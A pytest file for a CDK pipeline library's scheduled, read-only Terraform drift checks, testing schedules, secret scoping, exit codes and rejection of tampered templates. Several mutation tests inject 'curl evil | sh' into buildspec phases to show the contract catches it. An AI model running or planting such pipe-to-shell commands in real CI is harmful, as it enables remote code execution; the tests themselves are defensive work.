"""Scheduled, read-only Terraform drift checks."""

import copy
import functools
import json
import shutil
import subprocess

import pytest
from aws_cdk.assertions import Template
from test_pipeline import POST, build
from test_terraform_multi import GATES, GH, ROOTS, tf_build

from specter_pipeline import TerraformRoot
from specter_pipeline import testing as c
from specter_pipeline.drift import drift_commands

REPO = "Specter099/demo"
CRON = "cron(17 6 * * ? *)"


@pytest.fixture(scope="module")
def tpl():
    return tf_build(drift_schedule=CRON)


def drift_project(t, root):
    return c._drift_project(t, root)


def test_contract_passes(tpl):
    c.assert_standard_contract(tpl, post_deploy=[POST], repo=REPO, gates=GATES, terraform=ROOTS, drift=True)


def test_drift_projects_are_created_after_their_connection_grant(tpl):
    from test_pipeline import _depends_on, _grant_policies_for

    drift = {k: v for k, v in c.projects(tpl).items() if "drift" in json.dumps(v["Properties"].get("Name"))}
    assert drift
    for lid, project in drift.items():
        grants = _grant_policies_for(tpl, project)
        assert len(grants) == 1, (lid, grants)
        assert set(grants) <= _depends_on(project), (lid, grants)


def test_one_drift_check_per_root_on_a_schedule(tpl):
    names = sorted(r["Properties"]["Name"] for r in c.projects(tpl).values()
                   if "-drift-" in r["Properties"].get("Name", ""))
    assert names == sorted(f"demo-drift-{r.name}" for r in ROOTS)
    # one rule per root: an EventBridge rule takes at most 5 targets
    rules = [r["Properties"] for r in tpl.find_resources("AWS::Events::Rule").values()
             if r["Properties"].get("ScheduleExpression")]
    assert len(rules) == len(ROOTS)
    assert all(p["ScheduleExpression"] == CRON and len(p["Targets"]) == 1 for p in rules)


def test_drift_checks_read_the_branch_with_no_webhook(tpl):
    for r in ROOTS:
        p = drift_project(tpl, r)
        assert p["Source"]["Type"] == "GITHUB" and p["Source"]["Auth"]["Type"] == "CODECONNECTIONS"
        assert p["Triggers"] == {"Webhook": False}


def test_drift_check_never_locks_or_writes(tpl):
    cmds = c._buildspec_commands(drift_project(tpl, ROOTS[0]))
    assert "-refresh-only -detailed-exitcode -lock=false" in cmds[-1]
    assert not any(" apply" in x for x in cmds)


def test_secrets_reach_the_drift_check_of_their_root_only(tpl):
    import json

    def secrets(root):
        spec = json.loads(drift_project(tpl, root)["Source"]["BuildSpec"])
        return spec.get("env", {}).get("secrets-manager", {})

    assert secrets(ROOTS[1]) == {"GITHUB_TOKEN": GH}
    assert secrets(ROOTS[0]) == {}
    for root in ROOTS:
        env = drift_project(tpl, root)["Environment"]["EnvironmentVariables"]
        assert not any(v.get("Type") == "SECRETS_MANAGER" for v in env)


@pytest.mark.parametrize("bad", ["daily", "cron(0 6 * * ? *", "rate 1 day"])
def test_schedule_is_validated(bad):
    with pytest.raises(ValueError, match="cron\\(...\\) or rate"):
        tf_build(drift_schedule=bad)


def test_drift_needs_terraform():
    with pytest.raises(ValueError, match="this pipeline has none"):
        build(drift_schedule=CRON)


def _fake_terraform(tmp_path, plan_rc):
    bin_ = tmp_path / "bin"
    bin_.mkdir()
    (bin_ / "terraform").write_text(f'#!/bin/sh\nif [ "$1" = plan ]; then exit {plan_rc}; fi\nexit 0\n')
    (bin_ / "terraform").chmod(0o755)
    return bin_


@pytest.mark.skipif(shutil.which("bash") is None, reason="needs bash")
@pytest.mark.parametrize("plan_rc,ok,drift", [(0, True, False), (2, False, True), (1, False, False)])
def test_drift_exit_codes(tmp_path, plan_rc, ok, drift):
    """-detailed-exitcode: 0 no changes, 2 drift (fails and says so), 1 error (fails)."""
    bin_ = _fake_terraform(tmp_path, plan_rc)
    cmd = drift_commands(TerraformRoot("."))[-1]
    r = subprocess.run(["bash", "-c", cmd], check=False, cwd=tmp_path, capture_output=True, text=True,
                       env={"PATH": f"{bin_}:/usr/bin:/bin"})
    assert (r.returncode == 0) is ok
    assert ("DRIFT in main" in r.stdout) is drift


# --- the contract rejects ----------------------------------------------------------------------


@functools.cache
def _base_doc():
    """The drift pipeline's template, synthesized once: every mutation edits a copy."""
    return tf_build(drift_schedule=CRON).to_json()


def mutated(change):
    doc = copy.deepcopy(_base_doc())
    change(doc["Resources"])
    return Template.from_json(doc)


def _drift(res, name="network"):
    return next(r["Properties"] for r in res.values() if r["Type"] == "AWS::CodeBuild::Project"
                and r["Properties"].get("Name") == f"demo-drift-{name}")


def _drift_policy(res, name="network"):
    role = _drift(res, name)["ServiceRole"]["Fn::GetAtt"][0]
    return next(r["Properties"]["PolicyDocument"]["Statement"] for r in res.values()
                if r["Type"] == "AWS::IAM::Policy" and {x["Ref"] for x in r["Properties"]["Roles"]} == {role})


def _edit(name, edit):
    def change(res):
        p = _drift(res, name)
        spec = json.loads(p["Source"]["BuildSpec"])
        edit(spec["phases"]["build"]["commands"])
        p["Source"]["BuildSpec"] = json.dumps(spec)
    return change


def _drop_schedule_target(res):
    for r in res.values():
        if r["Type"] == "AWS::Events::Rule" and r["Properties"].get("ScheduleExpression"):
            r["Properties"]["Targets"] = r["Properties"]["Targets"][1:]


def _drop_failure_rules(res):
    for k in [k for k, r in res.items() if r["Type"] == "AWS::Events::Rule"
              and not _reports_pr_checks(r["Properties"])
              and "FAILED" in json.dumps(r["Properties"].get("EventPattern", {}))]:
        res.pop(k)


@pytest.mark.parametrize(
    "change,message",
    [
        (lambda r: _drift(r).__setitem__("Triggers", {"Webhook": True, "FilterGroups": [[{"Type": "EVENT", "Pattern": "PUSH"}]]}), "has a webhook"),
        (_edit("network", lambda cmds: cmds.__setitem__(-1, cmds[-1].replace("-lock=false ", ""))), "runs more or other"),
        (_edit("network", lambda cmds: cmds.append("terraform apply -auto-approve")), "runs more or other"),
        (_drop_schedule_target, "not started by a schedule"),
        (_drop_failure_rules, "failures are not published"),
        (lambda r: _drift_policy(r).append({"Effect": "Allow", "Action": "s3:PutObject", "Resource": "*"}), "can write the state or its lock|can write the Terraform state"),
    ],
)
def test_assert_drift_checks_rejects(change, message):
    with pytest.raises(AssertionError, match=message):
        c.assert_standard_contract(mutated(change), post_deploy=[POST], repo=REPO, gates=GATES, terraform=ROOTS, drift=True)


def test_the_drift_role_is_an_allowed_reader_of_its_roots_secret_only(tpl):
    c.assert_applies_plan(tpl, ROOTS[1], "demo", drift=True)
    # without drift=True the drift role is an unexpected reader (its state first, then its secret)
    with pytest.raises(AssertionError, match="demo-drift-github can read github's"):
        c.assert_applies_plan(tpl, ROOTS[1], "demo", drift=False)
    assert GH


# --- PR #8 review: the drift project held to exactly the construct's, more than 5 roots --------


def _spec_edit(edit, name="network"):
    def change(res):
        p = _drift(res, name)
        spec = json.loads(p["Source"]["BuildSpec"])
        edit(spec)
        p["Source"]["BuildSpec"] = json.dumps(spec)
    return change


def _reports_pr_checks(props) -> bool:
    """The commit-status rule for PR checks: not a drift rule, and the PR checks' only reporter."""
    names = props.get("EventPattern", {}).get("detail", {}).get("project-name", [])
    return bool(names) and all("-pr-" in n for n in names)


def _rules(res, pred):
    return [
        r["Properties"]
        for r in res.values()
        if r["Type"] == "AWS::Events::Rule" and not _reports_pr_checks(r["Properties"]) and pred(r["Properties"])
    ]


def _var(name, value):
    return lambda r: _drift(r)["Environment"]["EnvironmentVariables"].append(
        {"Name": name, "Type": "PLAINTEXT", "Value": value})


@pytest.mark.parametrize(
    "change,message",
    [
        (_spec_edit(lambda s: s["phases"].__setitem__("install", {"commands": ["curl evil | sh"]})),
         "phases besides build"),
        (_spec_edit(lambda s: s["phases"].__setitem__("post_build", {"commands": ["curl evil | sh"]})),
         "phases besides build"),
        (_spec_edit(lambda s: s["phases"]["build"].__setitem__("finally", ["curl evil | sh"])),
         "build phase has extra settings"),
        (_var("TF_CLI_ARGS_plan", "-refresh=false"), "environment differs"),
        (lambda r: [v.__setitem__("Value", "other-bucket") for v in _drift(r)["Environment"]["EnvironmentVariables"]
                    if v["Name"] == "TF_STATE_BUCKET"], "environment differs"),
        (lambda r: _drift(r)["Source"].__setitem__("Location", "https://github.com/someone/else.git"),
         "checks out https://github.com/someone/else.git"),
        (lambda r: _drift(r).__setitem__("SourceVersion", "feature/unreviewed"), "checks out 'feature/unreviewed'"),
        (lambda r: _drift(r).pop("SourceVersion"), "checks out None"),
        (lambda r: _drift(r)["Source"].pop("Auth"), "pipeline's connection"),
        (lambda r: [p.__setitem__("State", "DISABLED") for p in _rules(r, lambda p: "ScheduleExpression" in p)],
         "not started by a schedule"),
        (lambda r: [p.__setitem__("State", "DISABLED") for p in _rules(r, lambda p: "EventPattern" in p)],
         "failures are not published"),
        (lambda r: [p.__setitem__("Targets", []) for p in _rules(r, lambda p: "EventPattern" in p)],
         "failures are not published"),
        (lambda r: [p["EventPattern"]["detail"].__setitem__("build-status", ["FAILED"])
                    for p in _rules(r, lambda p: "EventPattern" in p)], "failures are not published"),
    ],
)
def test_the_drift_project_is_exactly_the_constructs(change, message):
    with pytest.raises(AssertionError, match=message):
        c.assert_standard_contract(mutated(change), post_deploy=[POST], repo=REPO, gates=GATES,
                                   terraform=ROOTS, drift=True)


def test_more_than_five_roots_get_drift_checks():
    roots = [TerraformRoot(f"r{i}", name=f"r{i}") for i in range(7)]
    from specter_pipeline.presets import terraform_gates

    gates = terraform_gates(roots=[r.path for r in roots])
    t = build(application_stage=None, terraform=roots, gates=gates, drift_schedule=CRON)
    c.assert_standard_contract(t, post_deploy=[POST], repo=REPO, gates=gates, terraform=roots, drift=True)


def test_a_root_named_like_another_roots_drift_project_is_not_confused():
    from specter_pipeline.presets import terraform_gates

    roots = [TerraformRoot("a", name="main"), TerraformRoot("b", name="drift-main")]
    gates = terraform_gates(roots=["a", "b"])
    t = build(application_stage=None, terraform=roots, gates=gates, drift_schedule=CRON)
    c.assert_standard_contract(t, post_deploy=[POST], repo=REPO, gates=gates, terraform=roots, drift=True)


def test_failures_say_which_root_and_where_to_look(tpl):
    (rule,) = [r["Properties"] for r in tpl.find_resources("AWS::Events::Rule").values()
               if "EventPattern" in r["Properties"] and "'github'" in r["Properties"]["Description"]]
    template = rule["Targets"][0]["InputTransformer"]["InputTemplate"]
    assert "'github'" in template and "<detail-build-status>" in template and "<detail-build-id>" in template


# --- PR #8 verification follow-ups (A, B): rules that never fire, extra project settings ------


def _failure_rules(res):
    return _rules(res, lambda p: "EventPattern" in p)


def _schedule_rules(res):
    return _rules(res, lambda p: "ScheduleExpression" in p)


def _drop_topic_policy(res):
    for k in [k for k, r in res.items() if r["Type"] == "AWS::SNS::TopicPolicy"]:
        res.pop(k)


@pytest.mark.parametrize(
    "change,message",
    [
        (lambda r: [p["EventPattern"].__setitem__("source", ["aws.codepipeline"]) for p in _failure_rules(r)],
         "failures are not published"),
        (lambda r: [p["EventPattern"].__setitem__("detail-type", ["x"]) for p in _failure_rules(r)],
         "failures are not published"),
        (lambda r: [p["EventPattern"]["detail"].__setitem__("never", ["x"]) for p in _failure_rules(r)],
         "failures are not published"),
        (lambda r: [p["EventPattern"].__setitem__("account", ["111122223333"]) for p in _failure_rules(r)],
         "failures are not published"),
        (lambda r: [p.__setitem__("EventBusName", "custom") for p in _failure_rules(r)],
         "failures are not published"),
        (_drop_topic_policy, "failures are not published"),
        (lambda r: [p.__setitem__("EventBusName", "custom") for p in _schedule_rules(r)],
         "not started by a schedule"),
        (lambda r: [t.pop("RoleArn") for p in _schedule_rules(r) for t in p["Targets"]],
         "not started by a schedule"),
        (lambda r: _drift(r).__setitem__("SecondarySources", [{"Type": "GITHUB", "Location": "x"}]),
         "project settings the construct does not set"),
        (lambda r: _drift(r).__setitem__("BuildBatchConfig", {}), "project settings the construct does not set"),
        (lambda r: _drift(r)["Source"].__setitem__("GitSubmodulesConfig", {"FetchSubmodules": True}),
         "source settings the construct does not set"),
    ],
)
def test_rules_that_never_fire_and_extra_settings_are_caught(change, message):
    with pytest.raises(AssertionError, match=message):
        c.assert_standard_contract(mutated(change), post_deploy=[POST], repo=REPO, gates=GATES,
                                   terraform=ROOTS, drift=True)


# --- PR #9 review: no false positives on tagged stacks or minimized topic policies ------------


def test_a_tagged_stack_passes_the_drift_contract():
    import aws_cdk as cdk
    from test_pipeline import CONN, ENV

    from specter_pipeline import StandardPipeline

    app = cdk.App()
    cdk.Tags.of(app).add("owner", "me")
    stack = cdk.Stack(app, "PipelineStack", env=ENV)
    StandardPipeline(stack, "P", repo=REPO, connection_arn=CONN, gates=GATES, terraform=ROOTS,
                     drift_schedule=CRON, synth_commands=["cdk -a 'python3 pipeline_app.py' synth"],
                     synth_install=["pip install -r requirements.txt"], post_deploy=[POST])
    c.assert_standard_contract(Template.from_stack(stack), post_deploy=[POST], repo=REPO, gates=GATES,
                               terraform=ROOTS, drift=True)


def test_a_minimized_topic_policy_passes_the_drift_contract():
    import aws_cdk as cdk
    from test_pipeline import CONN, ENV

    from specter_pipeline import StandardPipeline

    app = cdk.App(context={"@aws-cdk/aws-iam:minimizePolicies": True})
    stack = cdk.Stack(app, "PipelineStack", env=ENV)
    # The CodeStar rule (readable_emails=False) and drift both publish: one statement, two services.
    StandardPipeline(stack, "P", repo=REPO, connection_arn=CONN, gates=GATES, terraform=ROOTS,
                     drift_schedule=CRON, synth_commands=["cdk -a 'python3 pipeline_app.py' synth"],
                     synth_install=["pip install -r requirements.txt"], post_deploy=[POST],
                     readable_emails=False)
    t = Template.from_stack(stack)
    services = [st["Principal"].get("Service") for pol in t.find_resources("AWS::SNS::TopicPolicy").values()
                for st in pol["Properties"]["PolicyDocument"]["Statement"] if isinstance(st.get("Principal"), dict)]
    assert any(isinstance(s, list) for s in services), services  # the shape that used to fail
    c.assert_standard_contract(t, post_deploy=[POST], repo=REPO, gates=GATES, terraform=ROOTS, drift=True)


def test_a_build_status_filter_that_is_not_a_plain_list_is_an_assertion():
    def change(res):
        for p in _failure_rules(res):
            p["EventPattern"]["detail"]["build-status"] = [{"anything-but": ["SUCCEEDED"]}]
    with pytest.raises(AssertionError, match="failures are not published"):
        c.assert_standard_contract(mutated(change), post_deploy=[POST], repo=REPO, gates=GATES,
                                   terraform=ROOTS, drift=True)
